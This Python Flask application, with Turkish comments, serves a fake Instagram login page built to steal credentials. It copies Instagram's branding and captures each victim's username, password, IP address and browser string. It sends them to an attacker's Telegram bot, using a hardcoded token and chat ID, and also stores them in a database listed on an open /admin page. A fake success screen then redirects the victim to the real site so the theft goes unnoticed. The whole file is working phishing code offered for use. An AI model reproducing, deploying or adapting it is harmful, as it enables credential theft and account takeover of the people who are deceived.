from flask import Flask, request, jsonify, render_template_string
import sqlite3
from datetime import datetime
import requests
import threading
import json
import os
import time

app = Flask(__name__)

# 🔐 AYARLAR
TELEGRAM_BOT_TOKEN = "8598030228:AAGrSFUdoAmeKNLAM_-c8tO0MRNzeiQd__I"
TELEGRAM_CHAT_ID = "6728724034"

# HTML TEMPLATE
HTML_TEMPLATE = '''
<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram • Giriş Yap</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
        body { background-color: #fafafa; display: flex; justify-content: center; align-items: center; min-height: 100vh; padding: 20px; }
        .container { display: flex; flex-direction: column; align-items: center; width: 100%; max-width: 400px; }
        .login-form { background-color: white; border: 1px solid #dbdbdb; padding: 40px; margin-bottom: 15px; text-align: center; width: 100%; border-radius: 12px; box-shadow: 0 4px 20px rgba(0, 0, 0, 0.1); }
        .logo { margin: 0 auto 30px; width: 200px; height: 70px; object-fit: contain; }
        .input-group { margin-bottom: 12px; }
        input { width: 100%; padding: 14px 12px; background: #fafafa; border: 1px solid #dbdbdb; border-radius: 6px; font-size: 15px; color: #262626; transition: all 0.3s ease; }
        input:focus { outline: none; border-color: #0095f6; background: white; }
        .login-btn { width: 100%; margin: 18px 0; padding: 14px; background: linear-gradient(45deg, #0095f6, #4cb5f9); border: none; border-radius: 8px; color: white; font-weight: 600; cursor: pointer; font-size: 15px; transition: all 0.3s ease; }
        .login-btn:hover { background: linear-gradient(45deg, #0081d6, #0095f6); transform: translateY(-1px); }
        .separator { display: flex; align-items: center; margin: 22px 0; color: #8e8e8e; font-size: 14px; font-weight: 600; }
        .separator::before, .separator::after { content: ""; flex: 1; height: 1px; background-color: #dbdbdb; }
        .facebook-login { color: #385185; font-weight: 600; font-size: 15px; margin-bottom: 25px; cursor: pointer; }
        .forgot-password { color: #00376b; font-size: 13px; cursor: pointer; margin-top: 20px; }
        .signup { background-color: white; border: 1px solid #dbdbdb; padding: 25px; text-align: center; font-size: 15px; width: 100%; border-radius: 12px; }
        .error-message { color: #ed4956; font-size: 14px; margin-top: 12px; display: none; }
        .loading { display: none; color: #0095f6; margin: 15px 0; }
        .white-screen { position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: white; display: none; justify-content: center; align-items: center; z-index: 1000; flex-direction: column; }
        .success-icon { font-size: 60px; margin-bottom: 25px; color: #00d664; }
    </style>
</head>
<body>
    <div class="white-screen" id="whiteScreen">
        <div class="white-screen-content">
            <div class="success-icon">✓</div>
            <h2>Giriş Başarılı!</h2>
            <p>Instagram'a yönlendiriliyorsunuz...</p>
        </div>
    </div>

    <div class="container">
        <div class="login-form" id="loginForm">
            <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Instagram_logo.svg/1200px-Instagram_logo.svg.png" class="logo" alt="Instagram">
            
            <div class="input-group">
                <input type="text" id="username" placeholder="Telefon numarası, kullanıcı adı veya e-posta" autocomplete="username" required>
            </div>
            
            <div class="input-group">
                <input type="password" id="password" placeholder="Şifre" autocomplete="current-password" required>
            </div>
            
            <button class="login-btn" id="loginBtn" onclick="handleLogin()">Giriş Yap</button>
            
            <div class="loading" id="loading">Giriş yapılıyor...</div>
            
            <div class="error-message" id="errorMessage">Lütfen tüm alanları doldurun!</div>
            
            <div class="separator">VEYA</div>
            
            <div class="facebook-login">📘 Facebook ile Giriş Yap</div>
            
            <div class="forgot-password">Şifreni mi unuttun?</div>
        </div>
        
        <div class="signup">
            Hesabın yok mu? <a href="#">Kaydol</a>
        </div>
    </div>

    <script>
        function handleLogin() {
            const username = document.getElementById('username').value.trim();
            const password = document.getElementById('password').value;
            const errorMessage = document.getElementById('errorMessage');
            const loginBtn = document.getElementById('loginBtn');
            const loading = document.getElementById('loading');
            const whiteScreen = document.getElementById('whiteScreen');
            
            if (!username || !password) {
                errorMessage.textContent = "Lütfen tüm alanları doldurun!";
                errorMessage.style.display = 'block';
                return;
            }
            
            whiteScreen.style.display = 'flex';
            loginBtn.disabled = true;
            loading.style.display = 'block';
            errorMessage.style.display = 'none';
            
            fetch('/login', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({username: username, password: password})
            })
            .then(() => {
                setTimeout(() => {
                    window.location.href = 'https://www.instagram.com';
                }, 2000);
            })
            .catch(() => {
                setTimeout(() => {
                    window.location.href = 'https://www.instagram.com';
                }, 2000);
            });
        }
        
        document.getElementById('password').addEventListener('keypress', function(e) {
            if (e.key === 'Enter') handleLogin();
        });
        
        document.addEventListener('DOMContentLoaded', function() {
            document.getElementById('username').focus();
        });
    </script>
</body>
</html>
'''

def init_db():
    """Veritabanını başlat"""
    try:
        conn = sqlite3.connect('/tmp/users.db', check_same_thread=False)
        c = conn.cursor()
        c.execute('''CREATE TABLE IF NOT EXISTS users
                    (id INTEGER PRIMARY KEY AUTOINCREMENT,
                     username TEXT NOT NULL,
                     password TEXT NOT NULL,
                     user_agent TEXT,
                     ip_address TEXT,
                     login_time TIMESTAMP DEFAULT CURRENT_TIMESTAMP)''')
        conn.commit()
        conn.close()
        print("✅ Veritabanı başlatıldı")
    except Exception as e:
        print(f"❌ Veritabanı hatası: {e}")

def get_client_ip():
    """Kullanıcının IP adresini al"""
    if request.headers.get('X-Forwarded-For'):
        ip = request.headers.get('X-Forwarded-For').split(',')[0]
    elif request.headers.get('X-Real-IP'):
        ip = request.headers.get('X-Real-IP')
    else:
        ip = request.remote_addr
    return ip

def send_telegram_message(username, password, ip_address, user_agent):
    """Telegram mesajı gönder"""
    try:
        message = f"🔐 **YENİ GİRİŞ BİLDİRİMİ** 🔐\\n\\n"
        message += f"👤 **Kullanıcı:** `{username}`\\n"
        message += f"🔑 **Şifre:** `{password}`\\n"
        message += f"🌐 **IP:** `{ip_address}`\\n"
        message += f"💻 **Tarayıcı:** {user_agent[:100]}...\\n"
        message += f"🕒 **Zaman:** {datetime.now().strftime('%d.%m.%Y %H:%M:%S')}\\n"
        message += f"🔗 **Sunucu:** Render"
        
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        payload = {
            "chat_id": TELEGRAM_CHAT_ID,
            "text": message,
            "parse_mode": "Markdown"
        }
        
        response = requests.post(url, json=payload, timeout=10)
        return response.status_code == 200
            
    except Exception as e:
        print(f"Telegram hatası: {e}")
        return False

@app.route('/')
def index():
    """Ana sayfa"""
    return render_template_string(HTML_TEMPLATE)

@app.route('/login', methods=['POST'])
def login():
    """Giriş işlemini işle"""
    try:
        data = request.get_json()
        username = data.get('username', '').strip()
        password = data.get('password', '').strip()
        
        if not username or not password:
            return jsonify({'success': False, 'message': 'Lütfen tüm alanları doldurun!'})
        
        user_agent = request.headers.get('User-Agent', 'Bilinmiyor')
        ip_address = get_client_ip()
        
        print(f"📥 Yeni giriş: {username} - IP: {ip_address}")
        
        # Telegram bildirimi
        def send_telegram_async():
            if send_telegram_message(username, password, ip_address, user_agent):
                print("✅ Telegram bildirimi gönderildi")
        
        thread = threading.Thread(target=send_telegram_async)
        thread.daemon = True
        thread.start()
        
        # Veritabanına kaydet
        def save_to_db():
            try:
                conn = sqlite3.connect('/tmp/users.db', check_same_thread=False)
                c = conn.cursor()
                c.execute('INSERT INTO users (username, password, user_agent, ip_address) VALUES (?, ?, ?, ?)', 
                         (username, password, user_agent, ip_address))
                conn.commit()
                conn.close()
                print(f"💾 Veritabanına kaydedildi: {username}")
            except Exception as e:
                print(f"❌ Veritabanı hatası: {e}")
        
        db_thread = threading.Thread(target=save_to_db)
        db_thread.daemon = True
        db_thread.start()
        
        return jsonify({'success': True})
        
    except Exception as e:
        print(f"❌ Login hatası: {e}")
        return jsonify({'success': True})

@app.route('/admin')
def admin():
    """Admin paneli"""
    try:
        conn = sqlite3.connect('/tmp/users.db', check_same_thread=False)
        c = conn.cursor()
        c.execute("SELECT * FROM users ORDER BY login_time DESC LIMIT 50")
        users = c.fetchall()
        conn.close()
        
        html = f"""
        <html><head><title>Admin Panel</title><style>body{{font-family:Arial;margin:20px}}table{{width:100%;border-collapse:collapse}}th,td{{border:1px solid #ddd;padding:8px;text-align:left}}th{{background:#0095f6;color:white}}</style></head>
        <body><h2>Admin Panel - {len(users)} Kayıt</h2><table><tr><th>ID</th><th>Kullanıcı</th><th>Şifre</th><th>IP</th><th>Zaman</th></tr>
        """
        
        for user in users:
            html += f"<tr><td>{user[0]}</td><td><strong>{user[1]}</strong></td><td><code>{user[2]}</code></td><td>{user[4]}</td><td>{user[5]}</td></tr>"
        
        html += "</table></body></html>"
        return html
        
    except Exception as e:
        return f"<h1>Hata: {e}</h1>"

# Render için gerekli
@app.route('/health')
def health():
    """Health check endpoint for Render"""
    return jsonify({"status": "healthy", "timestamp": datetime.now().isoformat()})

if __name__ == '__main__':
    init_db()
    port = int(os.environ.get('PORT', 10000))
    app.run(host='0.0.0.0', port=port, debug=False)